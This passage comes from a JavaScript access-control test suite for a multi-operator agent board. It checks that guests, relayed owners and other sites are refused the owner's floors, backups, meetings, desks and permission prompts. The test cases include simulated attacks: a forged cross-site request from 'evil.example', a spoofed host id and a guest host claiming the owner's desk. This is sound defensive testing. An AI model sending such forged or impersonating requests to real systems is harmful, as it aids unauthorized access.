      const [mAfter, gAfter, oAfter] = [await main('/api/activity?limit=1000'), await one('/api/activity?limit=1000'), await own('/api/activity?limit=1000')];
      eq([gone(mAfter, 'rn-ours-now'), /rn-ours/.test(JSON.stringify(mAfter)), gone(gAfter, 'rn-vault-now'), gone(oAfter, 'rn-ours-now').includes('admin.channel.delete')], [[], false, [], true], 'a floor deleted from another building is named nowhere in a guest of the default building\'s activity; the owner still has it');
      eq(gAfter.rows.length > 0 && mAfter.rows.length > 0, true, 'and each guest still has its own floors\' activity');
      // The board's own name becomes a floor once an agent connects under it, and its rows are still the owner's alone.
      const asServer = { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': '(server)', 'x-agent': 'sly', ...hdr(guest({ op: 'op_sly', name: 'Sly', buildings: [mainB] })) };
      await (await fetch(`${B}/mcp`, { method: 'POST', headers: asServer, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 't', version: '1' } } }) })).text();
      eq((await own('/api/state')).channels.some((c) => c.channel === '(server)'), true, 'the fixture: an agent of a guest\'s is on "(server)", so the board has a floor of that name');
      eq([told((await main('/api/activity?limit=1000')).rows), told((await own('/api/activity?limit=1000')).rows).includes('admin.building.rename')], [[], true], 'and still none of the board\'s own rows is in a guest\'s activity; the owner has them');
      await post(B, '/api/admin/channel/delete', { channel: '(server)', confirm: '(server)' });
      // A floor that is not there yet is still one a guest of the default building's computer can bring its agent onto.
      const PR = JSON.parse(readFileSync('package.json', 'utf8')).protocol;
      const hh = { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...hdr(guest({ op: 'op_newfloor', name: 'Nia', buildings: [mainB] })) };
      const reg = await json(await fetch(`${B}/api/host/register`, { method: 'POST', headers: hh, body: JSON.stringify({ host_id: 'op_newfloor~pc', name: 'nia-pc', tmux: 'orch', protocol: PR, desks: [{ channel: 'rn-brand-new', agent: 'nia-dev', cwd: '/n/dev', session_id: 'nia-1' }] }) }));
      eq([reg.status, ((await own('/api/floor')).channels.find((c) => c.channel === 'rn-brand-new')?.desks ?? []).map((d) => d.agent)], [200, ['nia-dev']], 'a guest\'s computer still brings its agent onto a floor nobody has been on');
      await fetch(`${B}/api/relay/access`, { method: 'POST', headers: { 'content-type': 'application/json', ...hdr(owner()) }, body: JSON.stringify({ op: 'op_newfloor', buildings: [] }) });
      await post(B, '/api/admin/channel/delete', { channel: 'rn-brand-new', confirm: 'rn-brand-new' });
      // 0.19.8, G7: a floor moved into a building the guest's card opens
      // brought along the row naming the building it was in before. A move
      // between buildings is the owner's arrangement: no such row is a guest's.
      {
        const away = (await json(await post(B, '/api/admin/building/create', { name: 'Elsewhere' }))).body.id;
        await floor(B, 'mv-floor');
        await post(B, '/api/admin/floor/building', { channel: 'mv-floor', building: away });
        await post(B, '/api/admin/floor/building', { channel: 'mv-floor', building: shared });
        const moves = (b) => b.rows.filter((r) => r.kind === 'admin.floor.building').map((r) => `${r.channel} ${r.detail}`);
        const [g, o] = [await one('/api/activity?limit=1000'), await own('/api/activity?limit=1000')];
        eq([moves(o).includes('mv-floor moved to building "Elsewhere"'), g.rows.some((r) => r.channel === 'mv-floor')], [true, true], 'the fixture: the owner\'s activity has the floor\'s move through Elsewhere, and the guest has the floor\'s other rows');
        eq([moves(g), /Elsewhere/.test(JSON.stringify(g))], [[], false], 'a guest\'s activity has no row of a floor moving between buildings, and names no building it was in');
        await post(B, '/api/admin/channel/delete', { channel: 'mv-floor', confirm: 'mv-floor' });
        await post(B, '/api/admin/building/delete', { id: away });
      }
    }
    await post(B, '/api/admin/prompt/create', { title: 'Owner only', content: 'the owner\'s own words' });
    eq((await (await fetch(`${B}/api/prompts`)).json()).prompts.length, 1, 'the fixture: the owner has a saved prompt');
    eq((await (await fetch(`${B}/api/prompts`, { headers: hdr(guest()) })).json()).prompts, [], 'the owner\'s saved prompts are not its');
    // Bounded: a route that wrongly lets the guest through may be a stream
    // that never ends, and that is a red row, not a hung suite.
    const scope = async (method, path, body) => {
      const r = await fetch(`${B}${path}`, { method, signal: AbortSignal.timeout(5000), headers: { ...hdr(guest()), 'content-type': 'application/json' }, ...(body ? { body: JSON.stringify(body) } : {}) }).catch((e) => ({ status: 0, json: async () => ({ code: `no answer: ${e.name}` }) }));
      if (/event-stream/.test(r.headers?.get?.('content-type') ?? '')) { r.body?.cancel?.().catch(() => {}); return 'a stream opened'; }
      return (await json(r)).body?.code;
    };
    eq(await scope('POST', '/api/admin/building/create', { name: 'Mine' }), 'relay_guest_scope', 'building admin: refused');
    eq(await scope('GET', '/api/admin/backup'), 'relay_guest_scope', 'a backup: refused');
    const files = (who) => Promise.all(['restore', 'restore-floor', 'floors'].map((p) => unsent(`${B}/api/admin/backup/${p}`, sign(who), 200 * 1048576)));
    eq(await files(guest()), Array(3).fill([403, 'relay_guest_scope']), 'a 200 MB file to any of the three restore routes: refused before it is read');
    eq(await files(owner()), [null, null, null], '(the owner\'s is waited for)');
    // A new team makes the owner's host create folders and write files, and
    // only the route's own line refuses a guest (no scope rule reaches it;
    // QA's #82 review, 0.17.11).
    {
      const r = await fetch(`${B}/api/floor/team`, { method: 'POST', signal: AbortSignal.timeout(5000), headers: { ...hdr(guest()), 'content-type': 'application/json' }, body: JSON.stringify({ title: 'Guest Team', agents: [{ name: 'Dev' }] }) }).then(json);
      const chans = (await (await fetch(`${B}/api/floor`)).json()).channels.map((c) => c.channel ?? c.id ?? c);
      eq([r.status, r.body?.code, chans.some((c) => String(c).startsWith('guest-team'))], [403, 'relay_guest_scope', false], 'a new team from a guest: refused, and no floor made');
    }
    {
      // 0.17.13: the templates carry the board's floor ids for the owner's
      // wizard (teamFloorId); a guest makes no team and reads none of them.
      const g = await fetch(`${B}/api/floor/team/templates`, { signal: AbortSignal.timeout(5000), headers: hdr(guest()) }).then(json);
      const o = await fetch(`${B}/api/floor/team/templates`, { signal: AbortSignal.timeout(5000) }).then(json);
      eq([g.status === 200 || g.body?.code === 'relay_guest_scope', (g.body?.floors ?? []).length, (o.body?.floors ?? []).length > 0], [true, 0, true], 'the templates\' floor ids: the owner\'s, never a guest\'s');
    }
    // Push (board.push, 0.17.8): the summary names every operator's agents,
    // so it is the owner's; presence is the board machine's own word.
    eq(await scope('GET', '/api/push/summary'), 'relay_guest_scope', 'the push summary: refused to a guest');
    {
      const ps = await (await fetch(`${B}/api/push/summary`, { headers: hdr(owner()) })).json();
      assert(typeof ps.rev === 'string' && Array.isArray(ps.operators), 'the push summary: the relayed owner reads it');
      eq(await scope('POST', '/api/push/presence', { active: true }), 'relay_local_only', 'presence from a guest: refused');
      const r = await fetch(`${B}/api/push/presence`, { method: 'POST', headers: { ...hdr(owner()), 'content-type': 'application/json' }, body: JSON.stringify({ active: true }) });
      eq([r.status, (await r.json()).code], [409, 'relay_local_only'], 'presence from the relayed owner (a phone): refused, a phone is not at this desk');
    }
    {
      // Walk away (0.17.12): the board's setting; while on, the summary says
      // the operator is not at the desk whatever the app says.
      const post = (path, body, h = {}) => fetch(`${B}${path}`, { method: 'POST', headers: { ...h, 'content-type': 'application/json' }, body: JSON.stringify(body) }).then(json);
      const summary = async () => (await fetch(`${B}/api/push/summary`)).json();
      const st = async () => (await (await fetch(`${B}/api/state`)).json()).push;
      eq(await st(), { walk_away: false, walk_away_rev: 0 }, 'Walk away is off by default, never changed');
      eq((await post('/api/push/presence', { active: true })).status, 200, 'the fixture: the app says its operator is at the desk');
      const before = await summary();
      eq([before.present.active, before.present.walk_away], [true, undefined], 'Walk away off: the app\'s word stands');
      eq(await scope('POST', '/api/admin/push/walk-away', { on: true }), 'relay_guest_scope', 'Walk away from a guest: refused');
      eq((await post('/api/admin/push/walk-away', { on: 'yes' })).body.code, 'bad_walk_away', 'anything but true or false: refused');
      // QA 0.17.12 F3(c): the CSRF lock is on this route too (a guest is
      // refused by the relay first, so only a page on another site shows it).
      const xs = await post('/api/admin/push/walk-away', { on: true }, { origin: 'https://evil.example' });
      eq([xs.status, (await st()).walk_away], [403, false], 'Walk away from another site: refused, and still off');
      // QA 0.17.12 F3(b): a guest's /api/state carries no push.
      const gs = await (await fetch(`${B}/api/state`, { headers: hdr(guest()) })).json();
      eq([Array.isArray(gs.channels), 'push' in gs], [true, false], "a guest's /api/state: no Walk away");
      const r = await post('/api/admin/push/walk-away', { on: true });
      eq([r.status, r.body.walk_away, r.body.changed, r.body.walk_away_rev], [200, true, true, 1], 'Walk away on, its first change');
      eq(await st(), { walk_away: true, walk_away_rev: 1 }, 'and the page reads it on /api/state, with the count');
      eq([(await post('/api/admin/push/walk-away', { on: true })).body.walk_away_rev, (await st()).walk_away_rev], [1, 1], 'asked again with no change: the count stays');
      eq((await post('/api/push/presence', { active: true })).status, 200, 'the app says again that its operator is at the desk');
      const away = await summary();
      eq([away.present.active, away.present.walk_away], [false, true], 'Walk away on: the summary says away whatever the app says, so the service pushes');
      assert(away.rev !== before.rev, 'and the rev moves, so the service\'s long poll hears it at once');
      const ownerSet = await fetch(`${B}/api/admin/push/walk-away`, { method: 'POST', headers: { ...hdr(owner()), 'content-type': 'application/json' }, body: JSON.stringify({ on: true }) }).then(json);
      eq([ownerSet.status, ownerSet.body.changed], [200, false], 'the relayed owner may set it too, and the same value changes nothing');
      const offR = (await post('/api/admin/push/walk-away', { on: false })).body;
      eq([offR.walk_away, offR.walk_away_rev], [false, 2], 'Walk away off: its second change, counted');
      const back = await summary();
      eq([back.present.active, back.present.walk_away], [true, undefined], 'off again: the app\'s word stands again');
      // Two apps on one board (0.19.9, N3): each says its own word.
      await post('/api/push/presence', { active: false });
      const at = async () => (await summary()).present.active;
      await post('/api/push/presence', { active: true, app: 'app-one' });
      await post('/api/push/presence', { active: false, app: 'app-two' });
      eq(await at(), true, 'an idle app does not say away over the one in use');
      await post('/api/push/presence', { active: false, app: 'app-one' });
      eq(await at(), false, 'and with neither in use, the operator is away');
      await post('/api/push/presence', { active: true, app: 'not an id!' });
      await post('/api/push/presence', { active: false });
      eq(await at(), false, 'a word with no id it can use shares the slot of an app that sends none, as before');
      await post('/api/push/presence', { active: true });
    }
    eq(await scope('GET', '/api/floor/history/recent'), 'relay_guest_scope', 'history across the owner\'s hosts: refused');
    eq(await scope('GET', '/api/floor/turns?channel=private&agent=dev'), 'relay_guest_scope', 'a floor outside its card, read: refused');
    eq(await scope('POST', '/api/floor/chat', { channel: 'private', agent: 'dev', text: 'hi' }), 'relay_guest_scope', 'a floor outside its card, written: refused');
    eq(await scope('GET', `/api/floor/stream?desks=${encodeURIComponent(JSON.stringify([['open-floor', 'dev'], ['private', 'dev']]))}`), 'relay_guest_scope', 'a stream naming a floor outside its card: refused');
    eq((await json(await fetch(`${B}/api/floor/turns?channel=open-floor&agent=dev`, { headers: hdr(guest()) }))).status, 200, 'its own building\'s floor: read');
    const other = await (await fetch(`${B}/api/floor`, { headers: hdr(guest({ buildings: ['b_unknown000'] })) })).json();
    eq(other.channels.length, 0, 'a card naming a building this board does not have opens nothing');
    // A meeting room is named by its number alone, so the scope above (which
    // reads the floors a request names) never saw its floor (0.16.3): a
    // guest reaches a room only on its own buildings' floors.
    const made = async (channel) => (await json(await fetch(`${B}/api/floor/meeting`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ channel, agents: ['dev'] }) }))).body;
    const priv = await made('private');
    const mine = await made('open-floor');
    assert(priv.room?.id && mine.room?.id, priv.room?.id && mine.room?.id ? "the fixture: a meeting on each floor" : `the fixture: a meeting on each floor (${JSON.stringify([priv, mine])})`);
    const asGuest = (path, body) => fetch(`${B}${path}`, { method: 'POST', headers: { ...hdr(guest()), 'content-type': 'application/json' }, body: JSON.stringify(body) }).then(json);
    for (const [path, body] of [['/api/floor/meeting/touch', {}], ['/api/floor/meeting/open', {}], ['/api/floor/meeting/participants', { add: [], remove: ['dev'] }], ['/api/floor/meeting/hold', {}], ['/api/floor/meeting/end', { final: true }]]) {
      const r = await asGuest(path, { id: priv.room.id, ...body });
      eq([r.status, r.body?.code], [404, 'no_room'], `${path.split('/').pop()} of a room on a floor outside its card: no such room, to the guest`);
    }
    // A phone's two routes (board.mobile, "meetings"; task 376): a room's
    // message and its conversation are named by the room's number too.
    eq([(await asGuest('/api/floor/meeting/send', { id: priv.room.id, text: 'hi' })).status, (await asGuest('/api/floor/meeting/send', { id: priv.room.id, text: 'hi' })).body?.code], [404, 'no_room'], 'send to a room on a floor outside its card: no such room, to the guest');
    const gt = await json(await fetch(`${B}/api/floor/meeting/turns?id=${priv.room.id}`, { headers: hdr(guest()) }));
    eq([gt.status, gt.body?.code], [404, 'no_room'], "a room's conversation on a floor outside its card: no such room, to the guest");
    eq((await json(await fetch(`${B}/api/floor/meeting/turns?id=${mine.room.id}`, { headers: hdr(guest()) }))).status, 200, "a room's conversation on its own building's floor: read");
    eq((await json(await fetch(`${B}/api/floor/meetings`))).body.rows.find((x) => x.id === priv.room.id)?.ended_at ?? null, null, 'and the owner\'s room is untouched: still open, Dev still in it');
    // What the owner types to a room at the keyboard has no sender kept, and
    // a shipped phone reads none as its own (QA's v3, mobile-dev 17232): a
    // guest is told it is the owner's. Here the app has not yet said who the
    // owner is (/api/relay/hello comes later in this suite).
    {
      await fetch(`${B}/api/floor/meeting/send`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ id: mine.room.id, text: 'typed before any hello' }) });
      const froms = async (p) => (await json(await fetch(`${B}/api/floor/meeting/turns?id=${mine.room.id}`, { headers: p ? hdr(p) : {} }))).body?.sends?.filter((x) => x.text === 'typed before any hello').map((x) => x.from);
      eq([await froms(guest()), await froms(owner()), await froms()], [['the board owner'], [null], [null]], 'a guest reads the owner\'s keyboard message to a room as "the board owner"\'s while the board has no name for him; the owner, relayed or at the keyboard, reads no sender: it is his own');
      // `by` on the send (OR-162) never carries those words as a name.
      const bys = async (p) => (await json(await fetch(`${B}/api/floor/meeting/turns?id=${mine.room.id}`, { headers: p ? hdr(p) : {} }))).body?.sends?.filter((x) => x.text === 'typed before any hello').map((x) => x.by);
      eq([await bys(guest()), await bys(owner()), await bys()], [[{ kind: 'person', name: null, you: false }], [{ kind: 'person', name: null, you: true }], [{ kind: 'person', name: null, you: true }]], 'and its `by` says a person the board has no name for, never "the board owner" as a name: not the guest, and the owner\'s own on his phone and at the keyboard');
    }
    eq((await asGuest('/api/floor/meeting/touch', { id: mine.room.id, window: 'g-win' })).body?.live, true, 'a room on its own building\'s floor: reached');
    const gf = await (await fetch(`${B}/api/floor`, { headers: hdr(guest()) })).json();
    eq(gf.meetings.map((x) => x.channel), ['open-floor'], 'and /api/floor\'s open meetings are its floors\' only, as meetings_held are');
    // A held meeting is held for the side whose app held it (QA, PR #70 Low
    // 1): the page reopens a `held` meeting by itself, and that open clears
    // the hold, so the owner's held room opened on the guest's screen unasked.
    const rowOf = async (h) => {
      const f = await (await fetch(`${B}/api/floor`, { headers: h })).json();
      const m = f.meetings.find((x) => x.id === mine.room.id);
      return [m?.held ?? null, m?.held_other ?? false, f.meetings_held.some((x) => x.id === mine.room.id), 'held_op' in (m ?? {})];
    };
    eq((await json(await fetch(`${B}/api/floor/meeting/hold`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ id: mine.room.id, window: 'o-win' }) }))).body?.held, true, 'the owner\'s app quits with the room open: held');
    eq(await rowOf({}), [true, false, true, false], 'the owner\'s floor reads it as held, its own, to reopen');
    eq(await rowOf(hdr(guest())), [false, true, false, false], 'the guest\'s floor reads it as held on the other side: boxed, never reopened by itself, and nothing of whose op it was');
    eq((await asGuest('/api/floor/meeting/touch', { id: mine.room.id, window: 'g-win' })).body?.live, true, 'the guest opens it by a click');
    eq((await asGuest('/api/floor/meeting/hold', { id: mine.room.id, window: 'g-win' })).body?.held, true, 'and its app quits with the room open: held, by the guest');
    eq(await rowOf(hdr(guest())), [true, false, true, false], 'now the guest\'s floor reads it as its own hold');
    eq(await rowOf({}), [false, true, false, false], 'and the owner\'s as the other side\'s');
    // And back again (QA, PR #70 comment 7259813448: with the hold written
    // as COALESCE(?, held_op), the owner's hold, whose op is null, kept the
    // guest's, and no row saw it: every row before this held as the owner
    // first).
    const asOwner = (path, body) => fetch(`${B}${path}`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) }).then(json);
    eq((await asOwner('/api/floor/meeting/touch', { id: mine.room.id, window: 'o-win2' })).body?.live, true, 'the owner opens it by a click');
    eq((await asOwner('/api/floor/meeting/hold', { id: mine.room.id, window: 'o-win2' })).body?.held, true, 'and its app quits with the room open: held, by the owner, after the guest');
    eq(await rowOf({}), [true, false, true, false], 'the owner\'s floor reads it as its own hold again');
    eq(await rowOf(hdr(guest())), [false, true, false, false], 'and the guest\'s as the other side\'s');
    for (const r of [priv, mine]) await fetch(`${B}/api/floor/meeting/end`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ id: r.room.id, final: true }) });
  }

  console.log('\nM2: whose a desk is, and who may act on it');
  const work = async (hostId, p) => (await (await fetch(`${B}/api/host/work?host_id=${encodeURIComponent(hostId)}&wait=0`, { headers: { 'x-orchestratinator-key': KEY, ...(p ? sign(p) : {}) } })).json()).work ?? [];
  {
    const reg = (hostId, desks, p) => fetch(`${B}/api/host/register`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...(p ? sign(p) : {}) }, body: JSON.stringify({ host_id: hostId, name: hostId, protocol: JSON.parse(readFileSync('package.json', 'utf8')).protocol, desks }) });
    eq((await json(await reg('evil', [], guest()))).body?.code, 'relay_host_id', 'a guest\'s host with an id not its own: refused');
    eq((await json(await reg('op_g~mac', [{ channel: 'open-floor', agent: 'gdev', cwd: '/g/gdev' }, { channel: 'private', agent: 'gx', cwd: '/g/x' }], guest()))).status, 200, 'its own host registers through the relay');
    eq((await json(await reg('h-own', [{ channel: 'open-floor', agent: 'odev', cwd: '/o/odev' }]))).status, 200, 'and the owner\'s host at the keyboard');
    const f = await (await fetch(`${B}/api/floor`)).json();
    const desk = (ch, ag) => f.channels.find((c) => c.channel === ch)?.desks.find((d) => d.agent === ag);
    eq(desk('open-floor', 'gdev')?.hosted?.operator, { op: 'op_g', name: 'Gail' }, 'the guest\'s desk is the guest\'s');
    eq(desk('open-floor', 'odev')?.hosted?.operator, null, 'the owner\'s is the owner\'s');
    eq(desk('private', 'gx')?.hosted ?? null, null, 'a desk the guest\'s host named outside its card was not filed');
    eq([desk('open-floor', 'odev')?.mine, desk('open-floor', 'gdev')?.mine], [true, false], 'for the owner, its own desk is mine and the guest\'s is not');
    const gf = await (await fetch(`${B}/api/floor`, { headers: hdr(guest()) })).json();
    const gdesk = (ag) => gf.channels.find((c) => c.channel === 'open-floor').desks.find((d) => d.agent === ag);
    eq([gdesk('odev')?.mine, gdesk('gdev')?.mine], [false, true], 'for the guest, the other way round');
    // 0.19.7, item 5 (a): Open in VS Code and Open in Claude open on the
    // desk's host's screen, and a guest's own desk is hosted on the guest's
    // own computer, so the guest is at it. Refused before, in words that said
    // it was not (desktop-dev's walk, 0.19.4 and 0.19.6).
    {
      const local = async (path, agent, p) => { const r = await json(await post(B, path, { channel: 'open-floor', agent }, hdr(p))); return [r.status, r.body?.code ?? null, r.body?.error ?? '']; };
      await work('op_g~mac', guest());
      eq((await local('/api/floor/handback', 'gdev', guest())).slice(0, 2), [200, null], 'a guest\'s Open in VS Code on its own desk is let through');
      eq((await work('op_g~mac', guest())).map((w) => `${w.kind} ${w.agent}`), ['handback gdev'], 'and handed to its own host, on its own computer');
      const claude = await local('/api/floor/claude', 'gdev', guest());
      assert(claude[1] !== 'relay_local_only', `its Open in Claude is not refused as local only (${claude.join(' ')})`);
      await work('op_g~mac', guest());
      for (const path of ['/api/floor/handback', '/api/floor/claude', '/api/floor/attach', '/api/floor/signin']) {
        const r = await local(path, 'odev', guest());
        eq(r.slice(0, 2), [409, 'relay_local_only'], `${path} from the guest on the owner's desk: refused as before`);
        assert(/computer the board runs on/.test(r[2]), `${path}: in the same words`);
        eq((await local(path, 'gdev', guest({ op: 'op_other', name: 'Ola' }))).slice(0, 2), [409, 'relay_local_only'], `${path} from another guest on Gail's desk: refused, it is not that guest's computer`);
        eq((await local(path, 'gdev', owner())).slice(0, 2), [409, 'relay_local_only'], `${path} from the owner relayed (a phone) on Gail's desk: refused`);
      }
      // Step b: Sign in's browser and the folder dialog, on the guest's own computer.
      const signin = await local('/api/floor/signin', 'gdev', guest());
      assert(signin[1] !== 'relay_local_only', `a guest's Sign in on its own desk is not refused as local only (${signin.join(' ')})`);
      // Its host says it has a folder dialog of its own, as the app's does.
      await fetch(`${B}/api/host/register`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...sign(guest()) }, body: JSON.stringify({ host_id: 'op_g~mac', name: 'op_g~mac', protocol: JSON.parse(readFileSync('package.json', 'utf8')).protocol, desks: [{ channel: 'open-floor', agent: 'gdev', cwd: '/g/gdev' }], folders: [], roots: [], dialog: true }) });
      const pick = async (host_id, p) => { const r = await json(await post(B, '/api/floor/pick', { host_id }, hdr(p))); return [r.status, r.body?.code ?? null]; };
      eq(await pick('op_g~mac', guest()), [200, null], 'a guest\'s folder dialog on its own host is let through');
      eq((await work('op_g~mac', guest())).filter((w) => w.kind === 'pick').length, 1, 'and handed to its own host');
      eq(await pick('h-own', guest()), [403, 'relay_host_id'], 'on the owner\'s host it is refused, as any work a guest asks of another host is');
      eq(await pick('op_g~mac', owner()), [409, 'relay_local_only'], 'and the owner relayed (a phone) is refused the guest\'s, as the owner\'s own');
      await work('op_g~mac', guest());
    }
    // A question on the owner's desk is the owner's to answer: it needs the
    // owner, and not the guest (desktop-dev's walk, Pat's "1 need you").
    await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY },
      body: JSON.stringify({ host_id: 'h-own', events: [{ type: 'ask', channel: 'open-floor', agent: 'odev', session_id: 's-odev', request_id: 'q-own', kind: 'permission', tool: 'Write', tool_input: { file_path: 'x' }, summary: 'Write: x', options: [{ n: 1, text: 'Yes' }, { n: 3, text: 'No' }] }] }) });
    const asks = async (p) => { const j = await (await fetch(`${B}/api/floor`, { headers: p ? hdr(p) : {} })).json(); return [j.queue.map((q) => q.agent), j.totals.awaiting, j.channels.find((c) => c.channel === 'open-floor').awaiting]; };
    eq(await asks(), [['odev'], 1, 1], 'the owner\'s floor counts its own desk\'s question as needing it');
    eq(await asks(guest()), [[], 0, 0], 'the guest\'s floor does not');
    eq((await json(await reg('op_g~mac', [{ channel: 'open-floor', agent: 'gdev', cwd: '/g/gdev' }, { channel: 'open-floor', agent: 'odev', cwd: '/g/steal' }], guest()))).status, 200, 'the guest\'s host naming the owner\'s desk registers');
    eq((await (await fetch(`${B}/api/floor`)).json()).channels.find((c) => c.channel === 'open-floor').desks.find((d) => d.agent === 'odev').hosted.host_id, 'h-own', 'and the owner\'s desk stays the owner\'s host\'s');
    // The protocol probe's result is its own operator's (0.17.3, costmo: the
    // banner "showed up on the other user's computer when I connected").
    {
      const differed = (v) => ({ version: v, ok: false, total: 32, differed: [{ what: 'a row', saw: 'x' }] });
      await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY }, body: JSON.stringify({ host_id: 'h-own', events: [{ type: 'canary', canary: differed('9.9.1') }] }) });
      await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...sign(guest()) }, body: JSON.stringify({ host_id: 'op_g~mac', events: [{ type: 'canary', canary: differed('9.9.2') }] }) });
      const probes = async (p) => { const j = await (await fetch(`${B}/api/floor`, { headers: p ? hdr(p) : {} })).json(); return Object.fromEntries((j.hosts ?? []).filter((h) => ['h-own', 'op_g~mac'].includes(h.host_id)).map((h) => [h.host_id, h.canary?.version ?? null])); };
      eq(await probes(), { 'h-own': '9.9.1', 'op_g~mac': null }, 'the owner reads its own host\'s probe result, and not the guest\'s');
      const g = await probes(guest());
      eq([g['h-own'] ?? null, g['op_g~mac']], [null, '9.9.2'], 'the guest reads its own host\'s, and not the owner\'s');
      await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY }, body: JSON.stringify({ host_id: 'h-own', events: [{ type: 'canary', canary: { version: '9.9.1', ok: true, total: 32, differed: [] } }] }) });
      await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...sign(guest()) }, body: JSON.stringify({ host_id: 'op_g~mac', events: [{ type: 'canary', canary: { version: '9.9.2', ok: true, total: 32, differed: [] } }] }) });
    }
    const act =async (path, body, p) => (await json(await fetch(`${B}${path}`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify(body) }))).body?.code;
    eq(await act('/api/floor/interrupt', { channel: 'open-floor', agent: 'gdev' }), 'desk_not_yours', 'the owner at the keyboard cannot stop the guest\'s agent');
    const words = (await json(await fetch(`${B}/api/floor/interrupt`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ channel: 'open-floor', agent: 'gdev' }) }))).body?.error ?? '';
    assert(words.startsWith('That desk is Gail\'s:'), 'and is told whose it is, in a sentence', words);
    eq(await act('/api/floor/interrupt', { channel: 'open-floor', agent: 'odev' }, guest()), 'desk_not_yours', 'the guest cannot stop the owner\'s');
    eq(await act('/api/floor/permission', { channel: 'open-floor', agent: 'odev', request_id: 'r', decision: 'allow' }, guest()), 'desk_not_yours', 'nor answer its prompt');
    eq(await act('/api/floor/permission', { channel: 'open-floor', agent: 'gdev', request_id: 'r', decision: 'allow' }, owner()), 'desk_not_yours', 'nor the owner, relayed, the guest\'s');
    // 0.17.5 (costmo, 2026-12-03): "AskUserQuestion prompts should be able
    // to be answered anywhere there is an operator. Permissions are
    // different". Each prompt says whether this viewer may answer it.
    {
      const QS = [{ question: 'Which way?', header: 'Way', multiSelect: false, options: [{ label: 'Left' }, { label: 'Right' }] }];
      const ev = (hostId, agent, rid, p, more = {}) => fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...(p ? sign(p) : {}) },
        body: JSON.stringify({ host_id: hostId, events: [{ type: 'ask', channel: 'open-floor', agent, session_id: `s-${agent}`, request_id: rid, kind: 'question', tool: 'AskUserQuestion', tool_input: { questions: QS }, summary: 'a question', options: [], ...more }] }) });
      const view = async (p, ag) => { const j = await (await fetch(`${B}/api/floor`, { headers: p ? hdr(p) : {} })).json(); return { j, d: j.channels.find((c) => c.channel === 'open-floor').desks.find((d) => d.agent === ag) }; };
      // 0.17.6 (QA's 0.17.5 owed item): before the board is told the
      // owner's name, the guest still reads a name, never null ("its operator").
      {
        const pre = await view(guest(), 'odev');
        eq([pre.d.permission.answerable, pre.d.permission.answer_by?.name, pre.d.permission.answer_by?.you], [false, 'the board owner', false],
          'before the hello, the owner\'s permission names "the board owner" to a guest, and is not the guest\'s');
      }
      // The owner's name, as the board learns it from the relay's hello.
      await fetch(`${B}/api/relay/hello`, { headers: sign(owner()) });
      // The owner's Write permission (q-own, above) on odev.
      let v = await view(guest(), 'odev');
      eq([v.d.permission.answerable, v.d.permission.answer_by, v.j.needs.some((n) => n.agent === 'odev')], [false, { name: 'Chris', host: 'h-own', you: false }, false],
        'the owner\'s permission, to the guest: not answerable, says who answers it and on which computer, and is not on the guest\'s Needs you');
      v = await view(null, 'odev');
      eq([v.d.permission.answerable, v.d.permission.answer_by ?? null], [true, null], 'to the owner, its own permission is answerable');
      v = await view(guest({ name: 'Chris' }), 'odev');
      eq(v.d.permission.answer_by?.you, true, 'answer_by.you: the same name on another computer (costmo as a guest on his PC)');
      // And the other way (0.17.6): costmo the owner on his Mac reading the
      // permission of an agent his PC runs, where he is the guest "Chris".
      {
        const chris = guest({ op: 'op_c', name: 'Chris' });
        eq((await json(await reg('op_c~pc', [{ channel: 'open-floor', agent: 'cdev', cwd: '/c/cdev' }], chris))).status, 200, 'the fixture: a guest named as the owner registers its host and agent');
        await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...sign(chris) },
          body: JSON.stringify({ host_id: 'op_c~pc', events: [{ type: 'ask', channel: 'open-floor', agent: 'cdev', session_id: 's-cdev', request_id: 'cq-1', kind: 'permission', tool: 'Bash', tool_input: { command: 'ls' }, summary: 'Bash: ls', options: [{ n: 1, text: 'Yes' }, { n: 3, text: 'No' }] }] }) });
        const own = await view(null, 'cdev');
        eq([own.d?.mine, own.d?.permission?.answerable, own.d?.permission?.answer_by], [false, false, { name: 'Chris', host: 'op_c~pc', you: true }],
          'answer_by.you, the other way: the owner reading a permission on the PC\'s agent, whose operator has the owner\'s name');
        eq((await view(guest(), 'cdev')).d?.permission?.answer_by?.you, false, 'and to a guest of another name it is not you');
        await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...sign(chris) }, body: JSON.stringify({ host_id: 'op_c~pc', events: [{ type: 'ask', channel: 'open-floor', agent: 'cdev', request_id: 'cq-1', gone: true }] }) });
        await fetch(`${B}/api/host/unregister`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...sign(chris) }, body: JSON.stringify({ host_id: 'op_c~pc' }) });
      }
      // A question on the guest's agent, and one on the owner's (behind the permission).
      await ev('op_g~mac', 'gdev', 'gq-1', guest());
      v = await view(null, 'gdev');
